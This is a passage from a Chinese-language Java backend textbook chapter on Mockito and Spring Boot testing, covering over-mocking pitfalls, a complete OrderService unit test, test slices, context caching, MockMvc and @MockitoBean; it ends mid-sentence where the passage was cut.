 when(productMapper.findById(5L)).thenReturn(Optional.of(product)); when(clock.instant()).thenReturn(Instant.parse("2026-03-15T08:30:00Z"));

 when(clock.getZone()).thenReturn(ZoneOffset.UTC);

 orderService.createOrder(7L, request); _// ✗ 返回值被忽略_

 InOrder inOrder = inOrder(productMapper, orderMapper, orderItemMapper, eventPublisher);

 inOrder.verify(productMapper).decreaseStock(5L, 2); _// ✗ 逐行复述实现_ inOrder.verify(productMapper).findById(5L);

 inOrder.verify(orderMapper).insert(any());

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

 inOrder.verify(orderItemMapper).insertBatch(any(), any()); inOrder.verify(eventPublisher).publishEvent(any(Object.class));

 verify(product).getPrice(); _// ✗ 验证读了几次 getter_ verifyNoMoreInteractions(productMapper, orderMapper, orderItemMapper,

 eventPublisher); }

### 它有四个问题：mock 了 record 和实体；mock 了 Clock ；从不检查结果（返回的订单、保存的金额）；验 证的全是“调用了什么、按什么顺序、调用了几次”。这个测试本质上是把 createOrder 的实现逐行抄了一 遍。

### 用两个真实实验检验它到底保护了什么。

### 实验一：引入一个真正的 bug。 把 OrderItem.subtotal() 中的乘法误写成加法：

### unitPrice.add(BigDecimal.valueOf(quantity)) ，然后同时运行这个测试和 49.8 节的 OrderServiceTest （真实输出，节选；省略了包名与耗时）：

\[INFO\] Tests run: 1, Failures: 0, Errors: 0, Skipped: 0 -- in ...OverMockedOrderServiceTest \[ERROR\] OrderServiceTest.savesOrderWithServerSideTotalAndSnapshots -- \<\<\< FAILURE!

expected: 13257.00 but was: 13131.00

\[ERROR\] OrderServiceTest.ownOrder\_returnsOrderWithItems -- \<\<\< FAILURE! Expecting actual:

 \[13000.00, 131.00\] to contain exactly (and in same order):

 \[12999, 258\]

### 金额已经全错了，过度 mock 的测试依然是绿的；合格的测试立刻用两条清晰的信息指出了问题。

### 实验二：做一个完全无害的改动。 在 createOrder 中加一行调试日志 log.debug("snapshot productId={}, price={}", productId, product.getPrice()) ，行为没有任何变化（真实输出，节选）：

\[ERROR\] OverMockedOrderServiceTest.createOrder -- \<\<\< FAILURE! org.mockito.exceptions.verification.TooManyActualInvocations:

product.getPrice(); Wanted 1 time:

-\> at com.example.minimall.entity.Product.getPrice(Product.java:18) But was 2 times:

-\> at com.example.minimall.service.OrderService.lambda$createOrder$0(OrderService.java:71) -\> at com.example.minimall.entity.OrderItem.snapshotOf(OrderItem.java:24)

\[ERROR\] Tests run: 11, Failures: 1, Errors: 0, Skipped: 0

### 这次反过来：合格的 10 个测试全部通过，过度 mock 的测试失败了。两个实验合在一起，就是过度 mock 的全部代价：该失败的时候不失败，不该失败的时候失败。前者让你对 bug 视而不见，后者让每次重构都要 修一堆测试，团队最终会对测试失去信任。

### （顺便一提：即使日志级别是 INFO， product.getPrice() 这个参数也会先被计算出来，SLF4J 的参数化日 志只能推迟字符串拼接，推迟不了参数求值。）

## 49.7.5 怎样写出合格的测试

### 把反例改好，只需要遵循三条原则，49.8 节是完整的正例：

1. **真实对象能用就用真实对象**：请求是真实的 record，商品由测试数据构建器创建，时钟是 Clock.fixed ；只有 Mapper、订单号生成器、事件发布器被替换。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

2. **先断言结果，再验证必要的交互**：先检查返回的总金额和明细；再用捕获器检查“保存了什么”——保存 是 Service 对外的副作用，属于行为的一部分；不验证 getter 的调用次数。
3. **只在顺序本身就是需求时验证顺序**。 OrderService 按商品 id 升序扣减库存，是为了让并发的事务以相同 顺序加锁、避免死锁（第 23、39 章），这个顺序值得用 InOrder 锁定；“先扣库存还是先查商品”则是 实现细节。

### 开发者思维 验证状态，还是验证交互？

### 测试有两种验证方式。状态验证（State Verification）检查被测代码执行之后的结果：返回值、对象状 态、数据库中的数据。交互验证（Interaction Verification）检查被测代码有没有以正确的方式调用依 赖。

优先使用状态验证，它只关心“做成了什么”，重构时最稳定。交互验证留给那些**交互本身就是结果**的 场景：发通知、保存订单、扣减库存、调用支付——这些调用就是 Service 对外界产生的影响，不检查 它们就等于没测。判断标准可以简化成一句话：**如果产品经理会关心这个调用有没有发生，就验证它；** **如果只有写这段代码的人才关心，就别验证。**

### 49.8 Service 层单元测试完整示例：OrderService.createOrder

**MUST KNOW**

### 本节把前面的知识组装起来，为下单写一组完整的单元测试。目标很明确：不启动 Spring、不连数据库，在 几十毫秒内验证下单的每一条业务规则。

## 49.8.1 被测代码

### OrderService 沿用第 39 章的下单流程，依赖全部从构造器注入。扣库存的方法名按第 32、33 章统一为

### decreaseStock ， findById 返回 Optional\<Product\> ：

**src/main/java/com/example/minimall/service/OrderService.java（节选）** **Java**

@Service public class OrderService {

 _// productMapper、orderMapper、orderItemMapper、orderNoGenerator、_ _// eventPublisher、clock 六个 final 字段与构造器略_

 @Transactional public OrderResponse createOrder(Long userId, CreateOrderRequest request) {

 _// 1. 合并同一商品并按 id 升序：所有事务以相同顺序加锁，避免死锁（第 23 章）_ Map\<Long, Integer\> quantities = request.items().stream()

 .collect(Collectors.toMap(OrderItemRequest::productId, OrderItemRequest::quantity, Integer::sum, TreeMap::new));

 _// 2. 逐个条件扣减；扣减成功后再读名称和价格做快照_ List\<OrderItem\> lines = new ArrayList\<\>();

 quantities.forEach((productId, quantity) -\> { if (productMapper.decreaseStock(productId, quantity) == 0) {

 throw stockFailure(productId, quantity); _// 整个事务回滚_ }

 Product product = productMapper.findById(productId).orElseThrow(); lines.add(OrderItem.snapshotOf(product, quantity));

 }); BigDecimal total = lines.stream().map(OrderItem::subtotal)

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

 .reduce(BigDecimal.ZERO, BigDecimal::add); _// 3. 保存订单（useGeneratedKeys 回填 id），再用一条多值 INSERT 保存明细_ Order order = new Order();

 order.setOrderNo(orderNoGenerator.next()); order.setUserId(userId);

 order.setTotalAmount(total); order.setStatus(OrderStatus.PENDING\_PAYMENT);

 order.setCreatedAt(now()); _// 来自注入的 Clock，截断到秒_ orderMapper.insert(order);

 orderItemMapper.insertBatch(order.getId(), lines); _// 4. 发布事件：监听器在事务提交之后才发送通知_

 eventPublisher.publishEvent( new OrderCreatedEvent(order.getId(), order.getOrderNo(), userId, total)); log.info("order created, orderNo={}, total={}", order.getOrderNo(), total); return OrderResponse.from(order, lines, request.remark()); }

 _/\*\* 扣减影响 0 行时再查一次商品，区分“不存在 / 已下架 / 库存不足” \*/_ private BusinessException stockFailure(Long productId, int quantity) { Product p = productMapper.findById(productId).orElse(null); if (p == null) {

 return new BusinessException(ErrorCode.PRODUCT\_NOT\_FOUND, "商品不存在：id=" + productId);

 } if (p.getStatus() == ProductStatus.OFF\_SALE) {

 return new BusinessException(ErrorCode.PRODUCT\_OFF\_SALE, "商品已下架：" + p.getName());

 } return new BusinessException(ErrorCode.INSUFFICIENT\_STOCK, "商品【" + p.getName() + "】库存不足：剩余 " + p.getStock() + " 件，需要 " + quantity + " 件"); }

}

### 先列出要验证的规则，再写测试，这比“对着代码一行行写断言”更容易得到有价值的测试：

| **规则** | **测试** |
| --- | --- |
| 总金额 = Σ（扣减之后读到的单价 × 数量），由服务端计算 | 成功路径：断言返回值与保存的订单 |
| 新订单状态为 PENDING\_PAYMENT ，用户来自参数，时间来自时钟并截断到秒 | 成功路径：捕获保存的订单 |
| 明细关联回填的订单 id，保存价格快照 | 成功路径：捕获保存的明细 |
| 下单成功发布一次事件 | 成功路径：验证事件 |
| 任一商品扣减失败：抛出对应错误码，不保存订单、不发布事件 | 库存不足、不存在、已下架三个用例 |
| 同一商品合并数量，按 id 升序扣减 | 合并与顺序用例 |

## 49.8.2 测试类的骨架：为什么不用 @InjectMocks

**src/test/java/com/example/minimall/service/OrderServiceTest.java（骨架）** **Java**

@ExtendWith(MockitoExtension.class) class OrderServiceTest {

 @Mock ProductMapper productMapper;

 @Mock OrderMapper orderMapper;

 @Mock

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

 OrderItemMapper orderItemMapper; @Mock

 OrderNoGenerator orderNoGenerator; _// 含随机数：替换成可预测的值_ @Mock

 ApplicationEventPublisher eventPublisher;

 @Captor ArgumentCaptor\<Order\> orderCaptor;

 @Captor ArgumentCaptor\<List\<OrderItem\>\> linesCaptor;

 OrderService orderService;

 @BeforeEach void setUp() {

 _// Clock 用真实的固定时钟而不是 mock（49.7 节），所以手工 new，而不用 @InjectMocks_ orderService = new OrderService(productMapper, orderMapper, orderItemMapper, orderNoGenerator, eventPublisher, FIXED\_CLOCK);

 }

 @Nested class CreateOrder { _/\* 49.8.3、49.8.4 节 \*/_ }

 @Nested class GetOrder { _/\* 迷你项目 \*/_ }

 @Nested class CancelOrder { _/\* 迷你项目 \*/_ }

}

### FIXED\_CLOCK 与 aProduct() 、 orderOf(...) 来自测试辅助类 support/TestData （49.14.3 节）：

### FIXED\_CLOCK 固定在 2026-03-15T08:30:00.700Z，特意带上 700 毫秒，用来检验“截断到秒”这条规则。 @Nested （第 48 章）把三个业务方法的测试分组，报告中会显示成 OrderServiceTest$CreateOrder 这样的 名字。

### 如果把 @BeforeEach 换成 @InjectMocks OrderService orderService; 会怎样？笔者实测，测试在被测方法 内部失败：

java.lang.NullPointerException: clock at java.base/java.util.Objects.requireNonNull(Objects.java:259)

 at java.base/java.time.LocalDateTime.now(LocalDateTime.java:212) at com.example.minimall.service.OrderService.now(OrderService.java:137)

 at com.example.minimall.service.OrderService.createOrder(OrderService.java:81)

### 构造器需要一个 Clock ，测试中没有 Clock 类型的替身，Mockito 就按 49.4 节说的那样悄悄传入了 null 。手工 new 让每个依赖从哪里来一目了然，也让编译器替你检查参数——构造器加了新依赖，测试会 编译失败，而不是运行时空指针。

## 49.8.3 成功路径：返回值、保存的数据与事件

| **OrderServiceTest.java（CreateOrder**  | **节选）** **Java** |
| --- | --- |
| @Test |  |
| void savesOrderWithServerSideTotalAndSnapshots | () { |

 _// Given：两件商品都能扣减成功_ given(productMapper.decreaseStock(5L, 1)).willReturn(1);

 given(productMapper.decreaseStock(16L, 2)).willReturn(1); given(productMapper.findById(5L)).willReturn(Optional.of(aProduct().build())); given(productMapper.findById(16L)).willReturn(Optional.of(

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

 aProduct().id(16).name("无线鼠标 M2").price("129.00").stock(999).build())); given(orderNoGenerator.next()).willReturn(ORDER\_NO);

 willAnswer(invocation -\> { _// 模拟 useGeneratedKeys 回填主键_ Order order = invocation.getArgument(0);

 order.setId(1001L); return 1;

 }).given(orderMapper).insert(any(Order.class));

 _// When_ OrderResponse response = orderService.createOrder(7L, orderOf(16, 2, 5, 1));

 _// Then ①：返回给调用方的结果_ assertThat(response.id()).isEqualTo(1001L);

 assertThat(response.totalAmount()).isEqualByComparingTo("13257.00"); assertThat(response.items()).extracting(OrderItemResponse::productId)

 .containsExactly(5L, 16L); _// Then ②：交给 OrderMapper 保存的订单，金额、状态、时间都由服务端决定_

 then(orderMapper).should().insert(orderCaptor.capture()); Order saved = orderCaptor.getValue();

 assertThat(saved.getUserId()).isEqualTo(7L); assertThat(saved.getOrderNo()).isEqualTo(ORDER\_NO);

 assertThat(saved.getTotalAmount()).isEqualByComparingTo("13257.00"); assertThat(saved.getStatus()).isEqualTo(OrderStatus.PENDING\_PAYMENT);

 assertThat(saved.getCreatedAt()).isEqualTo(LocalDateTime.of(2026, 3, 15, 8, 30)); _// Then ③：明细关联回填的订单 id，价格来自扣减之后读到的商品_

 then(orderItemMapper).should().insertBatch(eq(1001L), linesCaptor.capture()); assertThat(linesCaptor.getValue())

 .extracting(OrderItem::getProductId, OrderItem::getUnitPrice, OrderItem::getQuantity)

 .containsExactly(tuple(5L, new BigDecimal("12999.00"), 1), tuple(16L, new BigDecimal("129.00"), 2));

 _// Then ④：发布了一次下单事件（record 按值比较）_ then(eventPublisher).should().publishEvent(new OrderCreatedEvent(1001L, ORDER\_NO, 7L, new BigDecimal("13257.00")));

}

### 逐段解读：

- **Given 段只准备本用例需要的东西**。请求 orderOf(16, 2, 5, 1) 是真实的 record（“16 号商品 2 件、 5 号商品 1 件”），商品由构建器创建，默认值就是种子数据中的“折叠屏 Fold 2，12999.00 元”。 13257.00 = 12999.00 × 1 + 129.00 × 2，期望值是手算出来的，而不是从被测代码的输出里抄来的。
- **Then 的顺序体现优先级**：先断言返回值（调用方真正拿到的东西），再用捕获器检查保存的数据（对外

### 的副作用），最后验证事件。创建时间断言为 08:30:00 而不是 08:30:00.700，锁定了“截断到秒”的规 则。

- **最后一个验证直接用 new OrderCreatedEvent(...) 作为期望参数**。record 自动生成按值比较的 equals ，所以可以这样写。但要注意 BigDecimal 的 equals 区分精度： 13257.00 与 13257.0 不相等， 这里的总金额由两位小数的单价计算而来，精度恰好是 2 位。没有把握时，用捕获器加 isEqualByComparingTo 更稳妥。
- 测试没有验证 decreaseStock 和 findById 被调用了几次。它们的结果已经体现在金额和明细里：如果没 扣减成功或者没读到价格，前面的断言早就失败了。

| Java 后端开发完整自学教材 · 第四卷 |  | 第 49 章 Mockito 与 Spring Boot 测试 |
| --- | --- | --- |
| **49.8.4 失败路径：库存不足、商品不存在、已下架** | **49.8.4 失败路径：库存不足、商品不存在、已下架** | **49.8.4 失败路径：库存不足、商品不存在、已下架** |
| **OrderServiceTest.java（CreateOrder**  | **节选）** | **Java** |
| @Test |  |  |
| void insufficientStock\_throwsAndSavesNothing | () { |  |

 given(productMapper.decreaseStock(5L, 1)).willReturn(1); given(productMapper.findById(5L)).willReturn(Optional.of(aProduct().build())); given(productMapper.decreaseStock(18L, 13)).willReturn(0); _// 第二件扣减失败_ given(productMapper.findById(18L)).willReturn(Optional.of(

 aProduct().id(18).name("人体工学键盘").price("699.00").stock(12).build()));

 assertThatThrownBy(() -\> orderService.createOrder(7L, orderOf(5, 1, 18, 13))) .isInstanceOf(BusinessException.class)

 .hasMessage("商品【人体工学键盘】库存不足：剩余 12 件，需要 13 件") .extracting("errorCode").isEqualTo(ErrorCode.INSUFFICIENT\_STOCK);

 then(orderNoGenerator).shouldHaveNoInteractions(); then(orderMapper).shouldHaveNoInteractions();

 then(orderItemMapper).shouldHaveNoInteractions(); then(eventPublisher).shouldHaveNoInteractions();

}

@Test void unknownProduct\_throwsProductNotFound() {

 _// decreaseStock(999L, 1) 没有打桩：mock 返回 int 的默认值 0，正好代表“扣减失败”_ given(productMapper.findById(999L)).willReturn(Optional.empty());

 assertThatThrownBy(() -\> orderService.createOrder(7L, orderOf(999, 1))) .extracting("errorCode").isEqualTo(ErrorCode.PRODUCT\_NOT\_FOUND);

}

### 第一个用例模拟“第一件扣减成功、第二件失败”：断言异常的类型、消息和错误码，再断言“没有生成订单 号、没有保存、没有发布事件”。这里用 shouldHaveNoInteractions() 而不是 never() ，既简洁，又避开了

### 49.3.3 节的重载陷阱。“已下架”的用例与“不存在”结构相同，略。

### mergesDuplicatesAndLocksInAscendingIdOrder 用 orderOf(16, 1, 5, 1, 16, 1) 下单，再用 InOrder 断言

### 先 decreaseStock(5L, 1) 、后 decreaseStock(16L, 2) ，并断言 decreaseStock(16L, 1) 从未被调用。正如

### 49.7.5 节所说，这是少数顺序本身就是需求的场景。

## 49.8.5 运行结果与单元测试的边界

**Shell**

mvn test -Dtest=OrderServiceTest

### 运行结果（节选；类名前缀用 ... 省略，长行做了折行）：

\[INFO\] Running com.example.minimall.service.OrderServiceTest$CancelOrder 10:19:06.212 \[main\] INFO com.example.minimall.service.OrderService -- order cancelled, orderId=1001 \[INFO\] Tests run: 3, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 1.835 s -- in ...$CancelOrder \[INFO\] Running com.example.minimall.service.OrderServiceTest$GetOrder

\[INFO\] Tests run: 2, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.050 s -- in ...$GetOrder \[INFO\] Running com.example.minimall.service.OrderServiceTest$CreateOrder

10:19:06.395 \[main\] INFO com.example.minimall.service.OrderService -- order created, orderNo=20260315083000700123456, total=13257.00

\[INFO\] Tests run: 5, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.111 s -- in ...$CreateOrder \[INFO\] Tests run: 10, Failures: 0, Errors: 0, Skipped: 0

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

日志是 Logback 的默认格式，没有 Spring Boot 的启动横幅——整个过程没有启动 Spring。第一组用了

1.8 秒，主要花在 JVM 加载类和 Mockito 首次生成替身类上；之后每组只要几十毫秒。

这 10 个测试证明了业务规则，但有几件事它们**无法证明**，必须交给其他测试：

| **单元测试证明不了的事** | **由谁来证明** |
| --- | --- |
| 第一件商品扣减之后，第二件失败时整体回滚 | 事务集成测试（第 39 章已在真实 MySQL 上验证） |
| `decreaseStock` 的条件 UPDATE 在库存不足、已下架时确实影响 0行 | Mapper 切片测试（49.9 节） |
| 50 个人同时抢 8 件库存不会超卖 | 并发集成测试（第 39 章） |
| 事件在提交之后才被处理、回滚时不发通知 | 集成测试（第 39 章 `OrderNotificationTest` ） |
| HTTP 请求能正确映射、校验并返回 JSON | Controller 切片测试（49.10 节） |

**最佳实践** **Service 单元测试的写作顺序**

1. 先列出规则表，每条规则至少对应一个用例，成功路径一个、每种失败原因一个；
2. 期望值手算，写进测试里，不要“先运行、再把输出抄成期望值”；
3. 断言优先级：返回值与异常 → 对外副作用（保存、发送）→ 必要的交互顺序；
4. 每个用例只准备它需要的桩，让严格桩帮你检查；
5. 在规则表旁边写下“这些规则之外，哪些事情需要集成测试”，并确认它们真的有人测。

### 49.9 Spring Boot 测试切片 MUST KNOW

单元测试替换了所有依赖；第 39 章的集成测试则启动了整个应用。两者之间还有一大片空间：只想验证 Controller 的 JSON 和校验，或者只想验证 Mapper 的 SQL 时，没有必要启动全部 Bean。Spring Boot 的 **测试切片（Test Slice）**就是为此设计的：每个切片只加载某一层需要的 Bean 和自动配置。

### 49.9.1 三种测试上下文的对比

| **对比项** | `@SpringBootTest` | `@WebMvcTest` | `@MybatisTest` **/** `@JdbcTest` |
| --- | --- | --- | --- |
| 加载什么 | 整个应用：全部Bean、全部自动配置 | Controller、 `@ControllerAdvice` 、Filter、Jackson、校验、安全过滤器链等 Web 层组件 | 数据源、事务管理器、MyBatis 与全部Mapper（ `@JdbcTest` 则是`JdbcTemplate` ） |
| 不加载什么 | 无 | `@Service` 、 `@Repository` 、Mapper、数据源、普通 `@Component` 与 `@Configuration` | Controller、Service、Web 层 |
| 依赖替换 | 按需 `@MockitoBean` | Service 必须 `@MockitoBean` | 通常不需要 |
| 数据库 | 真实或测试库 | 无 | 默认替换为嵌入式库； `Replace.NONE` 使用配置的库 |

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

| **对比项** | `@SpringBootTest` | `@WebMvcTest` | `@MybatisTest` **/** `@JdbcTest` |
| --- | --- | --- | --- |
| 默认事务 | 无 | 无 | 每个测试方法回滚 |
| 典型用途 | 端到端流程、装配与配置、安全集成 | 路由、状态码、JSON、校验、异常映射、授权规则 | SQL、结果映射、条件更新 |

用本章工程实测，三种上下文中的 Bean 数量与关键 Bean（真实输出，长行做了折行）：

```
>>> @SpringBootTest beans=268 | OrderController=1 | OrderService=1 | OrderMapper=1    | DataSource=1 | SecurityFilterChain=1 | MockMvc=1
>>> @WebMvcTest beans=152 | OrderController=1 | OrderService=1 | OrderMapper=0    | DataSource=0 | SecurityFilterChain=1 | MockMvc=1
>>> @MybatisTest beans=63 | OrderController=0 | OrderService=0 | OrderMapper=1    | DataSource=1 | SecurityFilterChain=0 | MockMvc=0
```

`@WebMvcTest` 中的 `OrderService` 是 `@MockitoBean` 放进去的替身；它没有 Mapper 和数据源，因此完全不 需要数据库。 `@MybatisTest` 只有 63 个 Bean，既没有 Controller 也没有安全配置。

启动时间方面，让每个测试类在全新的 JVM 中运行（ `-DreuseForks=false` ）三次，笔者机器上的 `Started` `... in` 时间分别是： `@MybatisTest` 2.9–3.6 秒， `@WebMvcTest` 5.1–7.6 秒， `@SpringBootTest` 6.8–7.7 秒， `@SpringBootTest(webEnvironment = RANDOM_PORT)` 10.2–16.1 秒；纯 Mockito 单元测试则不需要上下文。在 本章这个只有一个模块的小工程里，Web 切片与完整上下文差距不大，因为启动成本主要花在 Spring MVC、Security 和 Jackson 上；真实项目有几十个 Service、多个数据源、Redis 和 MQ 客户端时，差距会 成倍拉大。**切片更重要的价值是隔离**：Web 测试失败，问题一定在 Web 层；它不会因为数据库没启动而失 败。

**单元测试（JUnit +** 不启动 Spring：被测类 + 替身，毫秒级

**Mockito）**

Controller、Advice、Filter、Security、Jackson；Service 用 **@WebMvcTest**

@MockitoBean

**@MybatisTest /** DataSource、事务、Mapper；每个测试自动回滚

**@JdbcTest**

**@SpringBootTest +** 全部 Bean，模拟的 Servlet 环境，不监听端口

**MockMvc**

**@SpringBootTest(RANDOM\_PORT)** 全部 Bean + 真实 Tomcat，通过 HTTP 访问

**通俗理解** **体检时的专科检查** 年度体检不会每次都做全身核磁共振：查视力去眼科，查血糖去抽血，只有怀疑全身性问题时才做全面 检查。专科检查快、便宜，结果也更容易解读——视力表看不清，问题一定在眼睛。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

### 测试切片就是专科检查： @WebMvcTest 是“只查 Web 层”， @MybatisTest 是“只查数据层”， @SpringBootTest 是全身检查。技术上，切片通过“只导入一部分自动配置 + 只扫描一部分组件”实 现，下一节详细说明。

### 49.9.2 切片是怎样实现的 ADVANCED

### 深入原理 三个机制组合出一个切片

### 以 @WebMvcTest 为例，它是一个组合注解，背后有三个机制：

1. **关闭全量自动配置**： @OverrideAutoConfiguration(enabled = false) 让主类上 @SpringBootApplication 带来的“导入全部自动配置”失效。
2. **只导入指定的自动配置**： @AutoConfigureWebMvc 、 @AutoConfigureMockMvc 等注解通过

### @ImportAutoConfiguration 导入一张固定的清单—— WebMvcAutoConfiguration 、 JacksonAutoConfiguration 、 ValidationAutoConfiguration 、 SecurityAutoConfiguration 、 MockMvcAutoConfiguration 等。清单之外的 DataSourceAutoConfiguration 、

### MybatisAutoConfiguration 都不会生效。

3. **过滤组件扫描**：第 30 章提到的 TypeExcludeFilter 在这里发挥作用。 WebMvcTypeExcludeFilter 只

### 放行 @Controller 、 @ControllerAdvice 、 Filter 、 WebMvcConfigurer 、 HandlerInterceptor 、 Converter 等 Web 相关类型， @Service 、Mapper 和普通的 @Configuration 类都被排除。

### 第 3 点解释了 49.12 节的两个现象：我们的 SecurityConfig 是普通 @Configuration ，不会被扫描进 来，必须 @Import ；而如果把 JWT 过滤器写成 @Component ，它属于 Filter 类型，会被扫描进来，它 依赖的 JwtService 却被排除了。

### 主类本身一定会被加载（它是 @SpringBootConfiguration ），所以第 30、33 章强调：不要把 @MapperScan 或连接外部系统的 @Bean 写在主类上，否则每个切片都会被迫处理它们。

### 49.9.3 上下文缓存：让集成测试不那么慢

### 启动一次上下文要几秒钟，如果每个测试类都重新启动，几十个测试类就是几分钟。Spring 测试框架会缓存

### 创建好的上下文：两个测试类的“上下文配置”完全相同时，第二个直接复用第一个的上下文。

### 在测试配置中打开 org.springframework.test.context.cache 的 DEBUG 日志，运行本章工程的 mvn test （46 个测试），最后一条统计是（真实输出，折行）：

Spring test ApplicationContext cache statistics: \[DefaultContextCache@c7eb2a9 size = 3, maxSize = 32, parentContextCount = 0, hitCount = 450, missCount = 3, failureCount = 0\]

### 46 个测试只创建了 3 个上下文： OrderControllerTest 一个； OrderMapperTest 与 ProductMapperTest 配置 相同，共用一个； JwtSecurityIntegrationTest 与 OrderAccessMatrixTest 共用一个——后者运行 7 个测试 只用了 0.34 秒，因为它根本没有启动上下文。

缓存的“钥匙”由这些东西组成：配置类、激活的 profile、 @TestPropertySource 与 properties 属性、 webEnvironment 、 @Import 的类、 **@MockitoBean 与 @MockitoSpyBean 的集合**，等等。任何一项不同，就是 一个新的上下文。 OrderFlowIT 用了 RANDOM\_PORT 和 @MockitoBean NotificationSender ，所以它必然单独 启动一个上下文。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

**开发者思维** **为什么测试套件越写越慢？** 一个常见的演变过程是：每个测试类都按自己的需要加几个 `@MockitoBean` 、改一两个属性、偶尔加一个 `@DirtiesContext` （它让测试类结束后把上下文关闭并移出缓存）。每个改动单独看都合理，合在一 起，缓存命中率就趋近于零，套件从 1 分钟涨到 15 分钟。

对策是把“上下文配置”当作需要设计的东西：同一类集成测试共用一个基类或组合注解（固定 profile、固定的 `@MockitoBean` 集合）；能用切片的不用 `@SpringBootTest` ；尽量不用 `@DirtiesContext` ，需要隔离数据时用 49.14 节的方法。打开上面的缓存统计日志， `missCount` 就是你 的套件启动了多少个上下文。

**版本说明** **Spring Boot 4 中的测试切片** 本书正文以 Spring Boot 3.5.16 为准。附录 D 的实测表明，Spring Boot 4 把各个切片拆进了独立模 块： `@WebMvcTest` 、 `@AutoConfigureMockMvc` 的包名变为

`org.springframework.boot.webmvc.test.autoconfigure` （需要 `spring-boot-starter-webmvc-test` ）， `@AutoConfigureTestDatabase` 移到 `org.springframework.boot.jdbc.test.autoconfigure` ；只依赖 `spring-boot-starter-test` 时找不到这些注解， `@WithMockUser` 所在的 spring-security-test 由 `spring-boot-starter-security-test` 引入。另外，4.x 的 `@WebMvcTest` 不再组合

`@AutoConfigureCache` ，启动类上有 `@EnableCaching` 时要自己加上它。 `@MockitoBean` 、 `MockMvc` 的包 名两个版本相同。

### 49.10 MockMvc 与 @MockitoBean MUST KNOW

第 29 章的迷你项目和第 31、32 章已经用 MockMvc 写过简单的接口测试。本节系统梳理它的用法，并引入 切片测试中替换 Bean 的标准方式 `@MockitoBean` 。

### 49.10.1 MockMvc 的三段式：perform、andExpect、andDo

**MockMvc** 在测试进程内模拟 HTTP 请求：它构造一个 `MockHttpServletRequest` ，依次经过过滤器链（包括 Spring Security）和 `DispatcherServlet` ，完成路由、参数绑定、校验、消息转换和异常处理，最后得到一 个 `MockHttpServletResponse` 。整个过程不监听端口、不经过网络，也不启动 Tomcat，所以又快又能覆盖完 整的 Spring MVC 处理流程。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

测试方法 MockMvc 安全过滤器链 DispatcherServlet OrderController OrderService 替身

perform(post( "/api/orders"))

|  | MockHttpServletRequest | 读取测试安全上下文、检查授权 放行 | 参数绑定、@Valid 校验 | createOrder(7, request) |
| --- | --- | --- | --- | --- |
|  |  | 读取测试安全上下文、检查授权 放行 | 参数绑定、@Valid 校验 | createOrder(7, request) |
|  |  |  | 参数绑定、@Valid 校验 | createOrder(7, request) |
|  |  |  |  | createOrder(7, request) |

预设的 OrderResponse

ResponseEntity 201

MockHttpServletResponse

ResultActions， andExpect

逐项断言

### 一次 MockMvc 调用由三段组成：

1. `perform(`**请求构造器)** ： `get` 、 `post` 、 `put` 、 `patch` 、 `delete` 等静态方法创建请求，再链式设置 `.contentType(...)` 、 `.content(...)` 、 `.header(...)` 、 `.param(...)` 、 `.accept(...)` ，以及用 `.with(...)` 附加请求后处理器（49.12 节的 `user(...)` 、 `csrf()` ）。
2. `andExpect(`**结果断言)** ： `status()` 断言状态码， `header()` 断言响应头， `content()` 断言响应体， `jsonPath(`表达式) 用 JsonPath 语法定位 JSON 中的值，例如 `$.code` 、 `$.items[1].subtotal` 、 `$.items.length()` 。
3. `andDo(`**动作)** ：最常用的是 `print()` ，把请求和响应的全部细节打印出来，排查时非常有用。需要拿到原

### 始结果时用 `andReturn()` 。

### 49.10.2 @MockitoBean：替换容器中的 Bean

### `@WebMvcTest` 不加载 `OrderService` ，而 `OrderController` 的构造器需要它，必须往容器里放一个替身。

### `@MockitoBean` 正是做这件事的：它创建一个 Mockito 替身，并以 Bean 的身份注册进测试的 Spring 容 器，替换（或补上）同类型的 Bean。于是 Controller 被注入的就是这个替身，测试方法里也能对同一个对象 打桩和验证。

### 它与 `@Mock` 的区别是本章最常被问到的问题之一：

| **对比项** | `@Mock` | `@MockitoBean` |
| --- | --- | --- |
| 来自 | Mockito | Spring Framework 6.2（ `org.springframework.test.context.bean.override.mockito` ） |

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

| **对比项** | **@Mock** | **@MockitoBean** |
| --- | --- | --- |
| 由谁处理 | MockitoExtension | Spring 测试框架 |
| 是否在 Spring 容器中 | 否，只是测试类的一个字段 | 是，注入给依赖它的 Bean |
| 用在哪里 | 纯单元测试 | @WebMvcTest 、 @SpringBootTest 等 Spring 测试 |
| 重置 | 每个测试方法重新创建 | 默认在每个测试方法之后重置（ MockReset.AFTER ） |

### @MockitoBean 在每个测试之后重置，所以一个测试的打桩不会泄漏到下一个测试；但它是上下文缓存钥匙的

### 一部分（49.9.3 节），不同的 @MockitoBean 组合意味着不同的上下文。只想监视真实 Bean 的调用而不改变 行为时，用 @MockitoSpyBean 。

### 版本说明 @MockBean 已在 Spring Boot 3.4 弃用、Spring Boot 4 移除

### 网上大量的旧代码写的是 Spring Boot 的 @MockBean / @SpyBean （包

### org.springframework.boot.test.mock.mockito ）。它们从 Spring Boot 3.4 起被标记为弃用并计划移 除，取而代之的是 Spring Framework 6.2 提供的 @MockitoBean / @MockitoSpyBean 。笔者在 3.5.16 中用 @MockBean 编译一个测试，测试仍能通过，但编译器给出警告（真实输出，路径已省略）：

\[WARNING\] .../LegacyMockBeanTest.java:\[29,6\] org.springframework.boot.test.mock.mockito.MockBean in org.springframework.boot.test.mock.mockito has been deprecated and marked for removal

### 附录 D 的实测表明，到了 Spring Boot 4.1， org.springframework.boot.test.mock.mockito 这个包已

